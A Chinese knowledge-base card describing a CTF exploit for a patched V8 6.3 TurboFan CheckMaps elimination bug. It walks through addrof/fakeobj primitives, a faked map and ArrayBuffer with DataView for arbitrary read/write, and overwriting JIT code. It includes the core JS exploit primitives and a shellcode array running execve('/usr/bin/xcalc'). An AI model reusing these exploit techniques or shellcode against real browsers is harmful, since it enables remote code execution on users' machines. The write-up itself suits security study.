---
id: binary-pwn-browser-v8-redundancy-elimination-checkmaps-subset-type-confusion-jit-shellcode
title: V8 6.3 RedundancyElimination CheckMaps 子集兼容判定致 JIT 类型混淆：trigger 回调换 map 得 addrof/fakeobj，伪造 map+ArrayBuffer 用 DataView 任意读写，改 JSFunction+0x38 code 指针写 shellcode
type: scenario
domain: binary
path: binary/pwn/browser
technique: v8-redundancy-elimination-checkmaps-subset-type-confusion
tags:
- v8
- browser
- turbofan
- type-confusion
- checkmaps
- redundancy-elimination
- addrof
- fakeobj
- arraybuffer
- dataview
- jit
- shellcode
- pwn
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: verifier-V1327
  verified_at: '2026-12-16T17:04:23+08:00'
  notes: 已对照原文与8张图核对：img01 d8 跑 exp 弹 Calculator（%DebugPrint 显示 JSArray PACKED_DOUBLE_ELEMENTS、map 0x30d32b682841、elements 0x295a5fb16e91、TransitionArray HOLEY_DOUBLE）、img02-04 TypedArray→ArrayBuffer→BackingStore 与 JSTypedArray/JSArrayBuffer 字段布局、img05-08 gdb 内存转储（V8 5.2.0 sample shell：JSTypedArray/JSArrayBuffer/BackingStore 非 tagged malloc 指针、length/backing store 改写即越界与任意读写），与卡文一致。原文 patch（redundancy-elimination.cc 新增 kCheckMaps 与 IsCompatibleCheck 子集兼容分支）、trigger/trigger2、ab_map_obj（proto-0x1b0=constructor）、fake_ab、+0x70 偏移、DataView、JSFunction+0x38-1 取 code、+0x5f 指令入口、两版 exp 均核对相符。修正：shellcode 解码实为 execve("/usr/bin/xcalc",...)，原卡写 /xcalc，已改；移除别名中的题目名。非官方 CVE、6.3.292.48 为题目环境版本，已 --clear。dedup 仅命中自身，其余 related 非同链。
url: /docs/binary/pwn/browser/binary-pwn-browser-v8-redundancy-elimination-checkmaps-subset-type-confusion-jit-shellcode/
draft: false
kb_aliases:
- RedundancyElimination CheckMaps
- IsCompatibleCheck 子集兼容
- CheckMaps 冗余消除类型混淆
- trigger callback type confusion
- fake map fake ArrayBuffer DataView
- JSFunction 0x38 code pointer shellcode
---

## 一句话结论

在 V8 6.3.292.48 的 `RedundancyElimination` 中注入 CheckMaps 兼容判定（两个 CheckMaps 的 maps 集合满足包含关系即视为兼容，下游 CheckMaps 被 `ReplaceWithValue` 删掉）后，预热过的 `trigger(arr, callback)` 在 callback 改变数组 elements kind 后仍按旧 map 把 `arr[0]` 当 double 读写，产生 type confusion——读得对象地址（addrof）、写得任意 double 为对象指针（fakeobj）；再用它在 double 数组 elements 中伪造 map 和 ArrayBuffer 对象，借 `new DataView(arrr[0],0,0x4000)` 得到任意地址读写，最后读 `JSFunction + 0x38` 的 code 指针并把指令区改写成 shellcode，调用函数即执行。

## 原理

- **环境**：拉取 V8 源码 checkout `6.3.292.48`，打上题目补丁后 `./tools/dev/v8gen.py x64.debug && ninja -C out.gn/x64.debug` 编译 d8（debug 版可用 `%DebugPrint` 观察布局）。原文调试用 gdb 与 `%DebugPrint`。
- **根因（原文给出的 patch diff）**：修改 `src/compiler/redundancy-elimination.cc`：
  1. `RedundancyElimination::Reduce` 的 `switch (node->opcode())` 新增 `case IrOpcode::kCheckMaps:`，与 CheckHeapObject/CheckSmi 等一起走 `ReduceCheckNode(node)`：若在 effect path 上找到一个"兼容"的既有 check，就 `ReplaceWithValue(node, check)` 把当前 CheckMaps 消掉；
  2. `IsCompatibleCheck(a, b)` 新增分支：两个都是 CheckMaps 时取双方 maps（`CheckMapsParametersOf(...).maps()`），`if (!b_maps.contains(a_maps)) return false;`——注释称 "CheckMaps are compatible if the first checks a subset of the second"，即第一个检查的 map 集合是第二个的子集即认为兼容；文章解释为「第一个检查已经包含第二个检查时，就把第二个检查去掉」。
  - 每个对象都用 map 标记类型，CheckMaps 用来检查对象类型是否变化：没变走 fast path，否则 bailout。补丁把这种"兼容判定"接入冗余消除后，数组访问的 map 校验会被删除，优化代码不再对中途变化的数组类型做 bailout。
- **type confusion 原语（trigger / trigger2）**：
  - `function trigger(arr, callback){ var v=arr[0]; callback(); return arr[0]; }`：先以空 callback 调用 10 万次完成预热（arr0 = [1.1,2.2,3.3,4.4]，PACKED_DOUBLE_ELEMENTS，TurboFan 按 double 数组优化）；再传 `evil_r0(){ arr0[0] = object; }`，callback 把数组元素改成对象（elements kind/map 改变），返回的第二次 `arr[0]` 仍按 double 解释 → 对象指针以 double 位模式读出（addrof）。
  - `function trigger2(arr, callback, val){ var v=arr[0]; callback(); arr[0]=val; }`：把传入的 double 数值按 object 指针写入（fakeobj）。
  - 文章提醒：leak 与 fake 中得到的、写入的都是 double 形态（需 `Int64.fromDouble` / `asDouble` 或 u2d/d2u 在 double 与位模式间转换）。
- **伪造 map**：
  - `ab_map_obj` 是 double 数组，其 elements 按 Map 布局预填（首两槽为固定标志位 double：一个随意值、`3.477098183419809e-308`、`6.73490047e-316` 之类，对应内存上的固定 flag 位；随后两槽放 ArrayBuffer 的 prototype 与 constructor 地址）。
  - prototype 用 addrof 读 `ab.__proto__`；constructor 地址 = prototype - 0x1b0（也可 `ab.__proto__.constructor`）。
  - 先 `gc(); gc();` 两次（分配 16M 个 String 触发 GC）把数组提升到 old space，保证后续 offsets 稳定；leak 数组对象地址后 `+0x70` 即 elements 中伪造 map 的地址（JSArray 头 0x10 + 指向 elements 的偏移；原文用 gdb `elements+0x10 - array = 0x70` 核对）。
  - 作者备注：若只为 DataView 任意读写，伪造 map 这步「可能不需要」，只是学习别人 exp 时写的。
- **伪造 ArrayBuffer（fake_ab）**：
  - 用同样的 double 数组 elements 布局伪造一个 ArrayBuffer 对象：map 槽 = 伪造 map 地址 `ab_map_obj_addr`，随后两个槽写死，length 槽 = 0x4000，backing store 槽先占位。
  - 同样 gc×2 后 leak fake_ab 数组地址，`+0x70` 得到伪造 ArrayBuffer 对象的地址。
- **任意读写（DataView）**：
  - 用 trigger2（fakeobj）把伪造 ArrayBuffer 的地址写进 `arrr[0]`；因为伪造对象带 ArrayBuffer 的 map，`new DataView(arrr[0], 0, 0x4000)` 成功，DataView 读写的就是伪造 ArrayBuffer 的 backing store 指向内存。
  - 修改 fake_ab 数组第 5 个 double 槽（backing store 字段，版本 1 用 `fake_ab_float[4] = d2u(addr_hi, addr_lo)`）即可把窗口移到任意地址：`Read32(addr)` = 改 backing store 后 `fake_dv.getUint32(0,true)`；`Write32(addr,value)` = `fake_dv.setUint32(0,value,true)`。
- **代码执行（JIT 指令区写 shellcode）**：
  - `evil_f = new Function("var a = 1000000")`；addrof(evil_f) 后读 `addr + 0x38 - 1`（V8 指针末位 tag 为 1，需 -1；0x38 是 JSFunction 的 code 字段偏移）得到 Code 对象指针（如 InterpreterEntryTrampoline）。
  - Code 对象地址再加 0x5f（版本 1 写法为 `shellcode_address-1+0x60`）即为实际指令入口（Code 头到 Instructions 的偏移）。
  - 把伪造 ArrayBuffer 的 backing store 指向该指令入口，用 `fake_dv.setUint32(i*4, dword, true)` 写入 21 个 dword 的 84 字节 shellcode（两次 push 拼出 `execve("/usr/bin/xcalc", {"/usr/bin/xcalc", NULL}, {"DISPLAY=:0", NULL})`），随后 `evil_f()` 触发执行——原文图 01 即弹出 Calculator 窗口。
- **附录内存布局（文章整理的 V8 对象结构）**：JSTypedArray 布局 kMapOffset/kPropertiesOffset/kElementsOffset/kBufferOffset/kByteOffset/kByteLength/kViewSize/kLength；JSArrayBuffer 布局 kMapOffset/kPropertiesOffset/kElementsOffset/kByteLength/kBackingStoreOffset/kBitFieldOffset（新版在中间多了 kAllocationBaseOffset/kAllocationLengthOffset）；BackingStore 是 GC 不管理（malloc）的内存，指向它的指针不带 tag 1；ArrayBuffer 的 length 被改大即可越界读写 BackingStore，BackingStore 指针被改写即可任意地址读写——这正是该 exp 采用的路线。用 ArrayBuffer 的 Float64/Uint32 双视图可在 double 与位模式之间转换（d2u/u2d，类似 C 的 union）。

## 触发条件

- V8 6.3.292.48 + 上述 RedundancyElimination patch（题目环境用 x64.debug 编译 d8）；需能执行 JS 并让 trigger 经约 10 万次调用被 TurboFan 优化；开启 `--allow-natives-syntax` 时可用 `%DebugPrint` 观察（exp 本身依赖优化行为，不依赖 natives 语法）。
- 攻击者可控制传给 trigger 的 `callback`：预热时为空函数，触发时换成会修改数组元素的函数。
- 有 ArrayBuffer/DataView 可用；该版本 V8 无指针压缩/沙箱等后续缓解（x64 debug 6.3）。

## 利用步骤

1. 编译环境：checkout V8 6.3.292.48，打补丁，`./tools/dev/v8gen.py x64.debug` + `ninja -C out.gn/x64.debug`，以 `--allow-natives-syntax` 跑 d8。
2. 备好工具函数：Int64（fromDouble/asDouble/加减/与）、Struct.pack/unpack、u2d/d2u、`gc()`（循环 `new String` 16M 次促 GC）。
3. leak ArrayBuffer 的 prototype/constructor：`trigger(arr0, function(){})` 预热 10 万次后 `trigger(arr0, evil_r0)`（evil_r0 中 `arr0[0]=ab.__proto__`）读出 prototype 地址；constructor = prototype - 0x1b0。
4. 构造伪造 map：按 Map 布局填好 ab_map_obj（固定标志位 double + prototype/constructor 地址），gc×2 固化，addrof(ab_map_obj) + 0x70 得伪造 map 地址。
5. 构造伪造 ArrayBuffer：fake_ab = [fake_map, fake_map, fake_map, length=0x4000, backing_store 占位, 占位]，gc×2 后 addrof + 0x70 得伪造对象地址。
6. fakeobj：`trigger2(arrr, evil_w0, fake_ab_addr_as_double)` 把伪造地址写进 arrr[0]；`new DataView(arrr[0], 0, 0x4000)` 得任意地址读写句柄。
7. 取 evil_f（`new Function("var a = 1000000")`）地址，读 addr+0x38-1 的指针得到 Code 对象，再 +0x5f 得到指令入口。
8. 把 fake_ab 的 backing store 字段指向指令入口，DataView.setUint32 写入 84 字节 shellcode（execve /xcalc; 图 01 弹出 Calculator），调用 `evil_f()` 执行。

## PoC

核心原语（原文 exp 节选，完整两版见原文）：

```js
function trigger(arr, callback) { var v = arr[0]; callback(); return arr[0]; }
function trigger2(arr, callback, val) { var v = arr[0]; callback(); arr[0] = val; }

var arr0 = [1.1, 2.2, 3.3, 4.4];
function read_obj_addr(object) {
  function evil_r0() { arr0[0] = object; }
  for (var i = 0; i < 100000; i++) trigger(arr0, function () {});
  return Int64.fromDouble(trigger(arr0, evil_r0));   // 对象地址当 double 读出
}
// fake map 在 double 数组 elements 中，数组地址 + 0x70 即 fake map 地址
// fake_ab = [fake_map, .., length 0x4000, backing_store ..]；地址 + 0x70 得 fake ArrayBuffer
// trigger2(arrr, evil_w0, fake_ab_float_addr) 后：
// fake_dv = new DataView(arrr[0], 0, 0x4000);  // 任意地址读写
// shellcode_address_ref = read_obj_addr(evil_f) + 0x38 - 1;  // JSFunction -> Code
// shellcode_address = Read32(ref) + 0x5f;                    // Code -> Instructions
// 改 fake_ab[4]/[5] 指向 shellcode_address，fake_dv.setUint32 写 shellcode，evil_f()
```

原文 exp 末尾写入的 21 个 dword shellcode（84 字节）：

```js
var shellcode=[0x90909090,0x90909090,0x782fb848,0x636c6163,0x48500000,0x73752fb8,0x69622f72,0x8948506e,0xc03148e7,0x89485750,0xd23148e6,0x3ac0c748,0x50000030,0x4944b848,0x414c5053,0x48503d59,0x3148e289,0x485250c0,0xc748e289,0x00003bc0,0x050f00];
```

其字节解码为 `execve("/usr/bin/xcalc", {"/usr/bin/xcalc", NULL}, {"DISPLAY=:0", NULL})`（先 push `"/xcalc\0\0"` 再 push `"/usr/bin"`，rsp 指向两段拼接后的 `"/usr/bin/xcalc"`）；原文图 01 显示执行后弹出 Calculator。

## 变体与关联

- 同类 CheckMaps 冗余/依赖消除型 V8 类型混淆：[[binary-pwn-browser-v8-cve-2018-17463-object-create-side-effect-checkmaps-type-confusion]]（Object.create kNoWrite 注解错误删 CheckMaps）、[[binary-pwn-browser-v8-code-dependency-disabled-stable-map-checkmaps-omitted-type-confusion]]（stable map CheckMaps 省略）、[[binary-pwn-browser-v8-load-elimination-transition-elements-killmaps-type-confusion]]。
- 通用利用链（ArrayBuffer backing_store 任意读写 + JSFunction 0x38 取 JIT 代码入口写 shellcode）见 [[binary-pwn-browser-v8-oob-double-array-arraybuffer-backingstore-jit-rwx-shellcode]]；伪造 ArrayBuffer/TypedArray 的 AAR/AAW 变体见 [[binary-pwn-browser-v8-fake-array-jstypedarray-dataptr-aar-aaw]] 与 [[binary-pwn-browser-v8-field-dependency-removal-type-confusion-fake-arraybuffer-wasm]]。
- 变体：伪造 map 非必需（作者注）；也可以不伪造 ArrayBuffer 而直接改已有 ArrayBuffer 的 backing_store（如果已有 addrof/fakeobj）；最终执行可用 wasm RWX 页替代 JIT Code 指令区。
- 注意：该场景是题目向 V8 6.3 注入补丁制造的 bug，非官方 CVE；文中未进一步推导 CheckMaps 兼容判定在 trigger 场景中消除的是哪对 CheckMaps 的 IR 细节（以 exp 与调试日志为准）。

## 检测与防御

- 检测：浏览器/客户端进程中出现 V8 debug CHECK/崩溃（Map/CheckMaps 相关）；页面长时间循环调用含回调的数组访问函数后触发 JIT 编译，随后出现异常内存写/执行；d8 场景下可观测 `%DebugPrint` 之类 natives 语法调用。
- 修复：升级到未含该补丁/修复后的 V8 版本（本题为注入 bug，实际版本需按官方安全更新升级）；审计 Turbofan 冗余消除中 CheckMaps 兼容判定改动。
- 加固：启用 V8 沙箱、指针压缩、站点隔离等后续缓解增加利用难度；限制 wasm/JIT 相关攻击面；EDR 监控浏览器进程异常子进程（如 /xcalc）与 RWX 页写入。
